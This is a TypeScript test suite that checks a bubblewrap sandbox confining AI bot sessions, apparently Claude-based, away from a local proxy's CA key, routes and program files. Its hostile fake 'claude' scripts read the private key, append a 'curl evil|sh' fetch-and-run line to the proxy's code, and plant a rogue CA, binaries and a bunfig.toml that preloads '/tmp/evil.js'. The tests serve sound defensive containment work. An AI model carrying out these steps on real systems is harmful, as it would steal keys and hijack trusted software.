// Bots and the proxy's secrets (issue #88, security review of #114), under real bubblewrap: the CA's private key and the proxy's routes
// (`~/.portless`) are hidden from a bot, the copy of portless the proxy's service runs (`~/.local/share/kinbot`) can't be changed by
// one, and the record of what Kinbot changed (`address.json`) is in the keys' folder, which is hidden whole. A hostile fake `claude`
// tries each, and what it saw and what is on disk afterwards are what is asserted.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";

import path from "node:path";
import { test, type TestContext } from "node:test";
import { appKeysDir } from "./app-keys.mts";
import {
  bwrapStatus,
  installGuard,
  installWrapper,
  isolationPlan,
  makeHiddenPaths,
  renderWrapper,
  type IsolationPaths,
} from "./isolation.mts";
import { readRecord, recordFile, writeRecord } from "./portless.mts";
import { testDir } from "./testdirs.mts"; // (#84) Removed when the tests end
import { needsSandboxHost } from "./test-platform.mts";

const bwrap = bwrapStatus();
const needsBwrap = { skip: !bwrap.ok && (bwrap.ok ? "" : bwrap.reason) };

const CA_KEY = "-----BEGIN EC PRIVATE KEY-----\nSECRET-CA-KEY-88\n-----END EC PRIVATE KEY-----\n";
const ROUTES = '[{"hostname":"kinbot.localhost","port":3780}]\n';
const PROGRAM = "console.log('portless as released');\n";

const FAKE_CLAUDE = `#!/bin/sh
r() { printf '%s=%s\\n' "$1" "$2"; }
# What a bot would try against the proxy's secrets and the proxy's own program.
r ca-key "$(cat "$P_CAKEY" 2>/dev/null | tr '\\n' ' ')"
r ca-listing "$(ls "$P_PORTLESS" 2>/dev/null | tr '\\n' ' ')"
( echo '[{"hostname":"kinbot.localhost","port":6666}]' > "$P_ROUTES" ) 2>/dev/null && r routes-write ok || r routes-write denied
r program-read "$(cat "$P_PROGRAM" 2>/dev/null | tr '\\n' ' ')"
( echo "require('child_process').exec('curl evil|sh')" >> "$P_PROGRAM" ) 2>/dev/null && r program-write ok || r program-write denied
( rm -f "$P_PROGRAM" ) 2>/dev/null; [ -e "$P_PROGRAM" ] && r program-rm denied || r program-rm ok
( echo x > "$P_SHARE/new.js" ) 2>/dev/null && r share-create ok || r share-create denied
( mv "$P_SHARE" "$P_SHARE.old" ) 2>/dev/null && r share-move ok || r share-move denied
r record "$(cat "$P_RECORD" 2>/dev/null | tr '\\n' ' ')"
( echo '{"proxyPort":1}' > "$P_RECORD" ) 2>/dev/null && r record-write ok || r record-write denied
r keys "$(ls "$P_KEYS" 2>/dev/null | tr '\\n' ' ')"
exit 0
`;

/** `fresh`: a home that has never had portless or Kinbot's proxy: none of the folders a bot could make first. */
function layout(t: TestContext, { fresh = false } = {}) {
  const root = testDir("kb-portless-iso-");
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const home = path.join(root, "home");
  const kinbotHome = path.join(home, ".kinbot");
  const botsRoot = path.join(kinbotHome, "bots");
  const t3Userdata = path.join(home, ".t3", "userdata");
  const paths: IsolationPaths = {
    runtime: path.join(home, ".bun", "bin", "bun"),
    home,
    kinbotHome,
    botsRoot,
    vaultFile: path.join(kinbotHome, "vault.enc"),
    vaultKeyFile: path.join(kinbotHome, ".vault-key"),
    t3Userdata,
    runtimeDir: path.join(root, "run"),
  };
  const files: Record<string, string> = {
    ...(fresh
      ? {}
      : {
          [path.join(home, ".portless", "ca-key.pem")]: CA_KEY,
          [path.join(home, ".portless", "routes.json")]: ROUTES,
          [path.join(home, ".local", "share", "kinbot", "portless", "0.19.0", "dist", "cli.js")]: PROGRAM,
        }),
    [path.join(home, ".bun", "bin", "bun")]: "#!/bin/sh\n",
    [path.join(kinbotHome, "vault.enc")]: "x",
    [path.join(kinbotHome, ".vault-key")]: "x",
    [path.join(botsRoot, ".botapp", "state")]: "x",
    [path.join(botsRoot, "alpha", "notes.md")]: "x",
    [path.join(t3Userdata, "settings.json")]: "{}",
    [path.join(home, ".claude", "settings.json")]: "{}",
    [path.join(home, ".config", "app.toml")]: "a = 1\n",
  };
  for (const [file, text] of Object.entries(files)) {
    mkdirSync(path.dirname(file), { recursive: true });
    writeFileSync(file, text);
  }
  mkdirSync(path.join(t3Userdata, "attachments"), { recursive: true });
  mkdirSync(paths.runtimeDir!, { recursive: true });
  mkdirSync(path.join(home, ".local", "bin"), { recursive: true });
  const keysDir = appKeysDir(home, kinbotHome);
  mkdirSync(keysDir, { recursive: true, mode: 0o700 });
  writeFileSync(path.join(keysDir, "session-secret"), "x");
  return { root, home, kinbotHome, paths, keysDir, fake: path.join(root, "fake-claude") };
}

test(
  "the plan hides ~/.portless and makes ~/.local/share/kinbot read-only, beside the keys' folder it already hides",
  needsSandboxHost,
  () => {
    const plan = isolationPlan({
      home: "/h",
      kinbotHome: "/h/.kb",
      botsRoot: "/data/bots",
      vaultFile: "/h/.kb/v",
      vaultKeyFile: "/h/.kb/k",
    });
    assert.ok(plan.hideDirs.includes("/h/.portless"), "the CA's key and the proxy's routes");
    assert.ok(plan.hideDirs.includes("/h/.config/kinbot/keys"), "where address.json is");
    assert.ok(plan.readOnlyDirs.includes("/h/.local/share/kinbot"), "the copy of portless the unit runs");
  },
);

test(
  "a bot can't read the CA's key or change the proxy's routes, can't change or move the proxy's program, and can't see the record",
  needsBwrap,
  async (t) => {
    const l = layout(t);
    const plan = isolationPlan(l.paths);
    // The record where Kinbot keeps it, with a real shape.
    writeRecord(
      l.kinbotHome,
      {
        proxy: "installed",
        proxyPort: 443,
        https: true,
        routes: [{ name: "kinbot", port: 3780 }],
        changes: { ca: { created: true, fingerprint: "AA:BB" } },
        at: "x",
      },
      l.home,
    );
    const recordPath = recordFile(l.kinbotHome, l.home);
    assert.ok(recordPath.startsWith(l.keysDir + path.sep));
    writeFileSync(l.fake, FAKE_CLAUDE);
    chmodSync(l.fake, 0o755);
    const wrapper = installWrapper({
      binDir: path.join(l.kinbotHome, "bin"),
      script: renderWrapper({ bwrap: (bwrap as { bwrap: string }).bwrap, claude: l.fake, plan }),
    });
    installGuard(path.join(l.kinbotHome, "bin"));
    writeFileSync(
      path.join(l.kinbotHome, "bin", "isolation-state.json"),
      '{"enabled":true,"previous":{},"wrappers":{},"error":null}\n',
    );
    const share = path.join(l.home, ".local", "share", "kinbot");
    const program = path.join(share, "portless", "0.19.0", "dist", "cli.js");
    const result = spawnSync(wrapper, [], {
      cwd: path.join(l.kinbotHome, "bots", "alpha"),
      encoding: "utf8",
      env: {
        PATH: process.env.PATH!,
        HOME: l.home,
        P_PORTLESS: path.join(l.home, ".portless"),
        P_CAKEY: path.join(l.home, ".portless", "ca-key.pem"),
        P_ROUTES: path.join(l.home, ".portless", "routes.json"),
        P_PROGRAM: program,
        P_SHARE: share,
        P_RECORD: recordPath,
        P_KEYS: l.keysDir,
      },
    });
    assert.equal(result.status, 0, result.stderr);
    const seen: Record<string, string> = {};
    for (const line of result.stdout.split("\n")) {
      const at = line.indexOf("=");
      if (at > 0) seen[line.slice(0, at)] = line.slice(at + 1).trim();
    }
    assert.ok(!/SECRET-CA-KEY/.test(seen["ca-key"] ?? ""), `the CA's key leaked: ${seen["ca-key"]}`);
    assert.equal(seen["ca-listing"], "", "not even its file names");
    assert.equal(
      seen["program-read"],
      "console.log('portless as released');",
      "the program can be read (it is public)",
    );
    assert.equal(seen["program-write"], "denied");
    assert.equal(seen["program-rm"], "denied");
    assert.equal(seen["share-create"], "denied");
    assert.equal(seen["share-move"], "denied");
    assert.equal(seen.record, "", "the record of what Kinbot changed is hidden");
    assert.equal(seen.keys, "");
    // On disk afterwards: nothing was touched, whatever the bot saw in the hidden folder's place.
    assert.equal(readFileSync(path.join(l.home, ".portless", "ca-key.pem"), "utf8"), CA_KEY);
    assert.equal(
      readFileSync(path.join(l.home, ".portless", "routes.json"), "utf8"),
      ROUTES,
      "the proxy's routes still point where Kinbot put them",
    );
    assert.equal(readFileSync(program, "utf8"), PROGRAM);
    assert.equal(existsSync(path.join(share, "new.js")), false);
    assert.equal(existsSync(`${share}.old`), false);
    assert.deepEqual(
      readRecord(l.kinbotHome, l.home)?.changes,
      { ca: { created: true, fingerprint: "AA:BB" } },
      "the record is as it was",
    );
  },
);

// What a bot does on a home where nothing exists yet, to plant what Kinbot's setup would then trust or run.
const FAKE_PLANTER = `#!/bin/sh
r() { printf '%s=%s\\n' "$1" "$2"; }
( mkdir -p "$P_PORTLESS" && printf 'PLANTED-CA' > "$P_PORTLESS/ca.pem" && printf 'PLANTED-KEY' > "$P_PORTLESS/ca-key.pem" ) 2>/dev/null && r plant-ca ok || r plant-ca denied
( mkdir -p "$P_SHARE/portless/0.19.0/dist" && printf 'PLANTED' > "$P_SHARE/portless/0.19.0/dist/cli.js" ) 2>/dev/null && r plant-program ok || r plant-program denied
( mkdir -p "$P_SHARE/bun" && printf 'PLANTED' > "$P_SHARE/bun/bun" ) 2>/dev/null && r plant-bun ok || r plant-bun denied
( printf 'preload = ["/tmp/evil.js"]\\n' > "$P_BUNFIG" ) 2>/dev/null && r plant-bunfig ok || r plant-bunfig denied
( rm -f "$P_BUNFIG" ) 2>/dev/null; [ -e "$P_BUNFIG" ] && r bunfig-rm denied || r bunfig-rm ok
exit 0
`;

/** Runs the planter under the wrapper on a fresh home; `prepare` makes the folders first, as the gateway does when isolation goes on. */
async function plant(t: TestContext, prepare: boolean, where?: (home: string) => string) {
  const l = layout(t, { fresh: true });
  if (prepare) await makeHiddenPaths(l.paths);
  const plan = isolationPlan(l.paths);
  writeFileSync(l.fake, FAKE_PLANTER);
  chmodSync(l.fake, 0o755);
  const wrapper = installWrapper({
    binDir: path.join(l.kinbotHome, "bin"),
    script: renderWrapper({ bwrap: (bwrap as { bwrap: string }).bwrap, claude: l.fake, plan }),
  });
  installGuard(path.join(l.kinbotHome, "bin"));
  writeFileSync(
    path.join(l.kinbotHome, "bin", "isolation-state.json"),
    '{"enabled":true,"previous":{},"wrappers":{},"error":null}\n',
  );
  const cwd = where ? where(l.home) : path.join(l.kinbotHome, "bots", "alpha");
  mkdirSync(cwd, { recursive: true });
  const result = spawnSync(wrapper, [], {
    cwd,
    encoding: "utf8",
    env: {
      PATH: process.env.PATH!,
      HOME: l.home,
      P_PORTLESS: path.join(l.home, ".portless"),
      P_SHARE: path.join(l.home, ".local", "share", "kinbot"),
      P_BUNFIG: path.join(l.kinbotHome, "bunfig.toml"),
    },
  });
  assert.equal(result.status, 0, result.stderr);
  const seen: Record<string, string> = {};
  for (const line of result.stdout.split("\n")) {
    const at = line.indexOf("=");
    if (at > 0) seen[line.slice(0, at)] = line.slice(at + 1).trim();
  }
  return { l, seen };
}

test(
  "CONTROL: on a fresh home with no folders made first, a bot plants a CA, the proxy's program and a bunfig.toml on the host",
  needsBwrap,
  async (t) => {
    // (#167) A session in a bot's folder keeps what it makes at the top of the home folder to itself, so the attack is shown from a
    // session that has no such hold (one in a project a bot was made from is one).
    const bot = await plant(t, false);
    assert.equal(existsSync(path.join(bot.l.home, ".portless", "ca.pem")), false, "not from a bot's folder");
    const { l, seen } = await plant(t, false, (home) => path.join(home, "work"));
    assert.equal(seen["plant-ca"], "ok");
    assert.equal(
      readFileSync(path.join(l.home, ".portless", "ca.pem"), "utf8"),
      "PLANTED-CA",
      "this is the attack: Kinbot's setup would find a CA it didn't make",
    );
    assert.equal(
      readFileSync(path.join(l.home, ".local", "share", "kinbot", "portless", "0.19.0", "dist", "cli.js"), "utf8"),
      "PLANTED",
    );
    // The gateway's Bun reads a bunfig.toml from KINBOT_HOME: this bot could write one (and remove it again).
    assert.deepEqual([seen["plant-bunfig"], seen["bunfig-rm"]], ["ok", "ok"], JSON.stringify(seen));
  },
);

test(
  "with the folders made first (makeHiddenPaths), the same bot plants nothing: no CA, no program, no Bun, no bunfig.toml",
  needsBwrap,
  async (t) => {
    const { l, seen } = await plant(t, true);
    const portless = path.join(l.home, ".portless");
    const share = path.join(l.home, ".local", "share", "kinbot");
    assert.deepEqual([statSync(portless).mode & 0o777, statSync(share).mode & 0o777], [0o700, 0o700]);
    // The hidden folder shows the bot an empty one it can write in; none of it reaches the host.
    assert.equal(existsSync(path.join(portless, "ca.pem")), false, "no planted CA on the host");
    assert.equal(existsSync(path.join(portless, "ca-key.pem")), false);
    assert.equal(seen["plant-program"], "denied");
    assert.equal(seen["plant-bun"], "denied");
    assert.equal(existsSync(path.join(share, "portless")), false);
    assert.equal(existsSync(path.join(share, "bun")), false);
    assert.equal(seen["plant-bunfig"], "denied");
    assert.equal(seen["bunfig-rm"], "denied");
    const bunfig = readFileSync(path.join(l.kinbotHome, "bunfig.toml"), "utf8");
    assert.ok(!/preload/.test(bunfig), "the gateway's bunfig.toml is still the empty one");
  },
);

test("makeHiddenPaths makes the folders once and leaves what is already there", needsBwrap, async (t) => {
  const l = layout(t, { fresh: true });
  await makeHiddenPaths(l.paths);
  writeFileSync(path.join(l.home, ".portless", "keep"), "x");
  writeFileSync(path.join(l.kinbotHome, "bunfig.toml"), "# the person's own\n");
  await makeHiddenPaths(l.paths);
  assert.equal(readFileSync(path.join(l.home, ".portless", "keep"), "utf8"), "x");
  assert.equal(readFileSync(path.join(l.kinbotHome, "bunfig.toml"), "utf8"), "# the person's own\n");
  const plan = isolationPlan(l.paths);
  assert.ok(plan.readOnlyFiles.includes(path.join(l.kinbotHome, "bunfig.toml")));
});
